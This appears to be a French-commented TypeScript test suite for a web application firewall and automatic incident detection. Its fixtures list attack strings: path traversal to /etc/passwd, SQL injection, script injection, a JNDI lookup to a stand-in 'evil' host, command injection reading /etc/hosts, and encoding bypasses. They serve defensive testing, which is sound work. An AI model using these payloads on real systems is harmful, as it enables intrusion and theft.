/**
 * Bouclier applicatif et détection automatique des incidents (01/12/2026) : les requêtes d'attaque sont refusées, une
 * adresse insistante est bloquée temporairement, la sécurité est alertée, un incident d'exploitation s'ouvre seul ; les
 * erreurs serveur et les tâches planifiées en échec ouvrent ou complètent un incident. Aucune route réelle de la
 * plateforme n'est refusée (balayage du catalogue complet).
 */
import { readFileSync } from 'node:fs';
import { describe, expect, it } from 'vitest';
import { buildApp } from '../src/app.js';
import { analyser, BOUCLIER_PARAMETRES } from '../src/core/bouclier.js';
import { ManualClock } from '../src/core/clock.js';
import { runScheduledJob } from '../src/core/jobs.js';
import { DEFAULT_PLUGINS } from '../src/plugins/index.js';
import type { SupervisionService } from '../src/plugins/plateforme/supervision.js';
import { definePlugin } from '../src/plugins/types.js';

const panne = definePlugin<null>({
  name: 'essai-panne',
  create: () => null,
  routes: (app) => { app.get('/v1/essai/panne', async () => { throw new Error('défaut simulé'); }); },
});

async function env(plugins = DEFAULT_PLUGINS) {
  const clock = new ManualClock('2026-12-01T09:00:00.000Z');
  const app = buildApp({ clock, seed: true, plugins, secrets: { auditHmacKey: 'k', providerSecrets: {}, commsProviderKeys: {} } });
  await app.ready();
  const req = (url: string, ip = '41.243.10.20', headers: Record<string, string> = {}, user?: string) =>
    app.inject({ method: 'GET', url, remoteAddress: ip, headers: { ...headers, ...(user ? { 'x-demo-user': user } : {}) } });
  const supervision = (app.ctx.ext.plateforme as { supervision: SupervisionService }).supervision;
  return { app, clock, req, supervision };
}

describe('Bouclier — signatures', () => {
  it('reconnaît les attaques courantes (remontée, fichiers sensibles, sondes, SQL, script, commande, octet nul, outils)', () => {
    const attaques: [string, string?][] = [
      ['/v1/public/receipts/..%2F..%2Fetc%2Fpasswd'], ['/../../etc/passwd'], ['/%252e%252e%252fetc/shadow'],
      ['/.env'], ['/.git/config'], ['/wp-login.php'], ['/wp-admin/'], ['/index.php'], ['/vendor/phpunit/src/Util/PHP/eval-stdin.php'],
      ["/v1/public/receipts?code=1' OR '1'='1"], ['/v1/x?q=1 UNION SELECT password FROM users'], ['/v1/x?id=1;DROP TABLE users'], ['/v1/x?q=sleep(5)'],
      ['/v1/x?q=<script>alert(1)</script>'], ['/v1/x?u=javascript:alert(1)'], ['/v1/x?q=${jndi:ldap://evil/a}'],
      ['/v1/x?f=a;cat /etc/hosts'], ['/v1/x?f=$(id)'], ['/v1/x%00.json'], ['/v1/public/receipts', 'sqlmap/1.7'], ['/', 'Nuclei - Open-source project'],
    ];
    for (const [url, ua] of attaques) expect(analyser(url, ua), url).not.toBeNull();
  });

  it('aucune des 1 700 routes réelles, ni le blog, ni un texte français ordinaire n’est refusé', () => {
    const cat = readFileSync(new URL('../../specs/routes-api.md', import.meta.url), 'utf-8');
    const chemins = [...cat.matchAll(/^\| (?:GET|POST|PUT|PATCH|DELETE) \| `([^`]+)` \|/gm)].map((m) => m[1]!.replace(/:[A-Za-z]+/g, 'VAL-0001'));
    expect(chemins.length).toBeGreaterThan(1600);
    for (const c of chemins) expect(analyser(c, 'Mozilla/5.0 (Linux; Android 13)'), c).toBeNull();
    for (const c of ['/blog/stationnement-intelligent', '/blog/documents-a-l-image-de-la-ville', '/verifier/Q-2026-000123',
      '/v1/public/receipts?code=QK7-55A&lang=fr', "/v1/x?q=L'impôt foncier de Kinshasa — barème 2026 & pénalités", '/v1/x?commune=Ngaliema&quartier=Ma%20Campagne',
      '/v1/x?texte=Paiement%20par%20Orange%20Money%20%E2%80%94%20re%C3%A7u', '/assets/index-3f9a2c.js', '/l/v?c=ABC123', '/v1/whatsapp/webhook?hub.mode=subscribe&hub.challenge=123']) {
      expect(analyser(c, undefined), c).toBeNull();
    }
  });
});

describe('Bouclier — refus, blocage temporaire, alerte, incident, levée', () => {
  it('5 requêtes d’attaque ⇒ adresse bloquée 15 min (même pour une requête saine), autre adresse servie ; alerte R28, incident, journal ; levée motivée par la sécurité', async () => {
    const { app, clock, req, supervision } = await env();
    const r1 = await req('/.env');
    expect(r1.statusCode).toBe(403);
    expect(r1.json()).toMatchObject({ code: 'REQUETE_REFUSEE', detail: 'Requête refusée.' }); // aucune indication de la règle
    for (let i = 0; i < BOUCLIER_PARAMETRES.seuilRefus - 1; i++) await req(`/wp-login.php?i=${i}`);
    const bloque = await req('/v1/public/ou-va-votre-argent');
    expect(bloque.statusCode).toBe(403);
    expect(bloque.json().code).toBe('ACCES_BLOQUE_TEMPORAIREMENT');
    expect(Number(bloque.headers['retry-after'])).toBeGreaterThan(0);
    expect((await req('/v1/public/ou-va-votre-argent', '102.68.1.1')).statusCode).toBe(200);
    expect((await req('/health')).statusCode).not.toBe(403); // sondes de santé jamais filtrées
    // Alerte unique, incident d'exploitation ouvert par la détection automatique, journal chaîné.
    expect(app.ctx.alerts.list().filter((a) => a.type === 'BOUCLIER_BLOCAGE')).toHaveLength(1);
    expect(supervision.incidents.all().some((i) => i.detection?.source === 'BOUCLIER')).toBe(true);
    const actions = app.ctx.audit.unsafeRawStorageForTamperTests().map((r) => r.action);
    // Journal agrégé (audit du 12/12/2026) : un seul événement « refus » par adresse et par fenêtre ; les
    // BOUCLIER_PARAMETRES.seuilRefus refus restent comptés dans l'événement de blocage.
    expect(actions.filter((a) => a === 'securite.bouclier.refus').length).toBe(1);
    expect(actions).toContain('securite.bouclier.blocage');
    expect(app.ctx.audit.unsafeRawStorageForTamperTests().find((r) => r.action === 'securite.bouclier.blocage')?.details).toMatchObject({ refus: BOUCLIER_PARAMETRES.seuilRefus });
    // Aucune adresse en clair dans le journal ni dans la vue des blocages.
    expect(JSON.stringify(app.ctx.audit.unsafeRawStorageForTamperTests())).not.toContain('41.243.10.20');
    const vue = (await req('/v1/plateforme/bouclier', '10.0.0.1', {}, 'u-rssi')).json();
    expect(vue.blocages[0].adresseMasquee).toBe('41.243.x.x');
    expect(JSON.stringify(vue)).not.toContain('41.243.10.20');
    // Levée : sécurité seule, motif obligatoire.
    const cle = vue.blocages[0].cle;
    const lever = (user: string, motif: string) => app.inject({ method: 'POST', url: `/v1/plateforme/bouclier/${cle}/levee`, remoteAddress: '10.0.0.1', headers: { 'x-demo-user': user, 'content-type': 'application/json' }, payload: JSON.stringify({ motif }) });
    expect((await lever('u-superadmin', 'Faux positif vérifié par l’exploitation')).statusCode).toBe(403);
    expect((await lever('u-rssi', 'court')).statusCode).toBe(400);
    expect((await lever('u-rssi', 'Faux positif vérifié avec le fournisseur')).statusCode).toBe(200);
    expect((await req('/v1/public/ou-va-votre-argent')).statusCode).toBe(200);
    // Sans levée, le blocage expire seul.
    for (let i = 0; i < BOUCLIER_PARAMETRES.seuilRefus; i++) await req(`/.git/HEAD?i=${i}`);
    expect((await req('/v1/public/ou-va-votre-argent')).statusCode).toBe(403);
    clock.advance((BOUCLIER_PARAMETRES.blocageMinutes + 1) * 60_000);
    expect((await req('/v1/public/ou-va-votre-argent')).statusCode).toBe(200);
  });

  it('un trafic normal intense derrière une même adresse d’opérateur (CGNAT) n’est jamais bloqué par le bouclier', async () => {
    const { req } = await env();
    for (let i = 0; i < 40; i++) expect((await req(`/v1/public/receipts/INCONNU-${i}`)).statusCode).not.toBe(403);
  });
});

describe('Détection automatique des incidents', () => {
  it('erreur serveur ⇒ un incident (circuit habituel, alerte à l’astreinte) ; répétitions comptées sur le même incident ; S2 au-delà de 20', async () => {
    const { app, req, supervision } = await env([...DEFAULT_PLUGINS, panne]);
    const r = await req('/v1/essai/panne');
    expect(r.statusCode).toBe(500);
    expect(r.json().detail).toBe('Erreur interne.'); // aucun détail interne exposé
    const inc = supervision.incidents.all().filter((i) => i.detection?.source === 'ERREUR_SERVEUR');
    expect(inc).toHaveLength(1);
    expect(inc[0]).toMatchObject({ status: 'DECLARE', declaredBy: 'detection-automatique', severity: 'S3' });
    expect(app.ctx.alerts.list().some((a) => a.type === 'INCIDENT_EXPLOITATION')).toBe(true);
    for (let i = 0; i < 19; i++) await req('/v1/essai/panne');
    const apres = supervision.incidents.all().filter((i) => i.detection?.source === 'ERREUR_SERVEUR');
    expect(apres).toHaveLength(1);
    expect(apres[0]!.detection!.occurrences).toBe(20);
    expect(apres[0]!.severity).toBe('S2');
  });

  it('tâche planifiée en échec ⇒ incident « tâche planifiée » (une seule fois par tâche ouverte)', async () => {
    const { app, supervision } = await env();
    runScheduledJob(app.ctx, 'essai.tache', () => { throw new Error('échec simulé'); });
    const inc = supervision.incidents.all().filter((i) => i.detection?.source === 'TACHE_PLANIFIEE');
    expect(inc).toHaveLength(1);
    expect(inc[0]!.title).toMatch(/essai\.tache/);
  });
});

describe('Encodage de contournement (audit du 12/12/2026)', () => {
  it('un caractère ordinaire encodé dans le chemin (« %6Dandates », « %6Cogin », « %70roviders ») est refusé avant toute route', async () => {
    const { app } = await env();
    for (const [i, url] of ['/v1/acces/%6Dandates', '/v1/auth/%6Cogin', '/v1/%70roviders/bitripay/webhooks', '/v1/fiscal/%72elationships/X/close', '/%2e%2e/etc/passwd'].entries()) {
      const r = await app.inject({ method: 'POST', url, remoteAddress: `102.68.9.${i + 1}`, headers: { 'content-type': 'application/json' }, payload: '{}' });
      expect(r.statusCode, url).toBe(403);
      expect(r.json().code, url).toBe('REQUETE_REFUSEE');
    }
  });

  it('les encodages légitimes (espaces, accents, apostrophes) restent acceptés', () => {
    for (const url of ['/v1/x/Ma%20Campagne', '/v1/x/Kinshasa%20%E2%80%94%20Gombe', '/v1/x/r%C3%A9gie', "/v1/x/l'%C3%A9tal"]) expect(analyser(url, undefined), url).toBeNull();
  });
});

describe('Bouclier — pas de blocage provoqué par un site tiers (audit du 12/12/2026)', () => {
  it('une requête d’attaque envoyée par le navigateur depuis un autre site est refusée mais ne compte pas pour le blocage', async () => {
    const { req } = await env();
    for (let i = 0; i < 10; i++) expect((await req(`/assets/x.png?q=<script>${i}`, '41.243.7.7', { 'sec-fetch-site': 'cross-site' })).statusCode).toBe(403);
    expect((await req('/v1/public/ou-va-votre-argent', '41.243.7.7')).statusCode).toBe(200);
  });
});
